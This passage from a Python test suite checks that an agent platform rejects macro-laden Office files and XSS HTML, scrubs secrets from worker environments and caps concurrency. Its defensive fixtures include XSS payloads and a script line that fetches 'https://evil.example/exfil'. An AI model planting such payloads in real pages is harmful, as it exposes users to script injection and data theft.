    disguised_docx = _make_zip_bytes(
        {
            "[Content_Types].xml": b'<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
            "word/document.xml": b"<w:document/>",
            "word/vbaProject.bin": b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1FAKEVBA",
        }
    )
    with pytest.raises(MmiError) as exc_vba:
        detect(
            disguised_docx,
            DeclaredInput(
                file_name="report.docx",
                declared_mime="application/vnd.openxmlformats-officedocument.wordprocessingml.document",
            ),
            limits,
        )
    assert exc_vba.value.code == "UNSUPPORTED_ACTIVE_CONTENT"


def test_malicious_active_html_xss_rejected_by_plan_and_inspector() -> None:
    """Active HTML / XSS payloads (<script>, inline event handlers, javascript:) are rejected."""
    for xss_payload in (
        "<script>alert(1)</script>",
        '<img src="x" onerror="alert(1)">',
        '<a href="javascript:alert(1)">click</a>',
        '<iframe src="https://evil.example/x"></iframe>',
    ):
        with pytest.raises(ArtifactGenError) as exc_plan:
            validate_plan(
                "html",
                {
                    "title": "Report",
                    "sections": [{"heading": "Summary", "paragraphs": [xss_payload]}],
                },
            )
        assert exc_plan.value.code in {"POLICY_DENIED", "EXTERNAL_URL_FORBIDDEN"}

    safe_plan = HtmlPlanV1(
        title="Clean Report",
        sections=[{"heading": "Overview", "paragraphs": ["Safe body text"]}],  # type: ignore[list-item]
    )
    malicious_html = (
        b"<!doctype html><html><head><title>Clean Report</title></head>"
        b"<body><h1>Clean Report</h1><h2>Overview</h2><p>Safe body text</p>"
        b"<script>fetch('https://evil.example/exfil')</script></body></html>"
    )
    with pytest.raises(ArtifactGenError) as exc_insp:
        inspect_artifact(malicious_html, "html", safe_plan, font_status="ok", warnings=[])
    assert exc_insp.value.code == "VERIFICATION_FAILED"


# ---------------------------------------------------------------------------
# 4. Subprocess Worker Confinement & ResourceGovernor Admission / Pressure
# ---------------------------------------------------------------------------


def test_subprocess_workers_enforce_python_isolated_scrubbed_env_rlimits_and_non_root(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    # Seed sensitive secrets into parent env
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "super-secret-aws-key")
    monkeypatch.setenv("AIAGENT_API_ASR_RPC_KEY", "ab" * 32)
    monkeypatch.setenv("DATABASE_URL", "postgresql://user:pass@localhost/db")

    art_env = SubprocessArtifactWorker._scrubbed_env(str(tmp_path))
    for secret_key in ("AWS_SECRET_ACCESS_KEY", "AIAGENT_API_ASR_RPC_KEY", "DATABASE_URL"):
        assert secret_key not in art_env
    assert art_env["TMPDIR"] == str(tmp_path)
    assert art_env["HOME"] == str(tmp_path)

    mmi_exec = SubprocessJailParserExecutor()
    mmi_env = mmi_exec._scrubbed_env(str(tmp_path))
    for secret_key in ("AWS_SECRET_ACCESS_KEY", "AIAGENT_API_ASR_RPC_KEY", "DATABASE_URL"):
        assert secret_key not in mmi_env
    assert mmi_env["TMPDIR"] == str(tmp_path)
    assert "HOME" not in mmi_env or mmi_env["HOME"] == str(tmp_path)

    # Verify both workers invoke Python with `-I` (isolated mode) and apply POSIX RLIMITs
    art_src = inspect.getsource(SubprocessArtifactWorker.execute)
    mmi_src = inspect.getsource(SubprocessJailParserExecutor.execute)
    rlimit_src = inspect.getsource(_apply_posix_rlimits)
    assert '"-I"' in art_src
    assert '"-I"' in mmi_src
    assert "RLIMIT_CPU" in rlimit_src
    assert "RLIMIT_FSIZE" in rlimit_src

    # Verify runtime process is non-root on POSIX (or document UID != 0 confinement expectation)
    if hasattr(os, "geteuid"):
        assert os.geteuid() != 0, "Worker tests should execute as non-root"


def test_resource_governor_lease_admission_ceiling_and_drain_pressure() -> None:
    """ResourceGovernor enforces concurrency ceilings, clean release, and drain/pressure admission denial."""
    prof = RESOURCE_PROFILES["development-core-2g"]

    def _healthy_snapshot() -> ResourceSnapshot:
        return ResourceSnapshot(
            captured_at_epoch=time.time(),
            cgroup=CgroupSnapshot(
                available=True,
                version="v2",
                memory_current_bytes=128 * 1024 * 1024,
                memory_max_bytes=2048 * 1024 * 1024,
                psi_some_avg10=0.0,
                psi_full_avg10=0.0,
                cpu_usage_usec=1000,
                cpu_quota_us=None,
                cpu_period_us=None,
                pids_current=10,
                pids_max=256,
            ),
            process=ProcessResourceSnapshot(
                pid=os.getpid(),
                rss_bytes=64 * 1024 * 1024,
                open_fds=32,
                fd_limit=1024,
                child_processes=0,
                threads=4,
            ),
            host_mem_total_bytes=4 * 1024 * 1024 * 1024,
            host_mem_available_bytes=2 * 1024 * 1024 * 1024,
            memory_source="cgroup_v2",
            observed_ram_limit_bytes=2048 * 1024 * 1024,
        )

    gov = ResourceGovernor(profile=prof, snapshot_provider=_healthy_snapshot)
    rc: ResourceClass = "parser"
    lease1 = gov.admit(rc, owner_key="owner-1", task_id="task-1", run_id="run-1", lease_epoch=1)
    assert gov.active_leases(rc) == 1

    # Fill up to class cap and verify next admission raises ResourceExhaustedError
    cap = prof.class_limits[rc].max_concurrency
    leases = [lease1]
    for i in range(1, cap):
        leases.append(
            gov.admit(rc, owner_key=f"owner-{i + 1}", task_id=f"task-{i + 1}", run_id=f"run-{i + 1}", lease_epoch=1)
        )
    assert gov.active_leases(rc) == cap

    with pytest.raises(ResourceExhaustedError):
        gov.admit(rc, owner_key="owner-overflow", task_id="task-ov", run_id="run-ov", lease_epoch=1)

    for lease in leases:
        gov.release(lease)
    assert gov.active_leases(rc) == 0

    # Entering drain mode rejects new admissions immediately
    gov.enter_drain()
    with pytest.raises(ResourceExhaustedError):
        gov.admit(rc, owner_key="owner-drain", task_id="task-d", run_id="run-d", lease_epoch=1)
    gov.exit_drain()
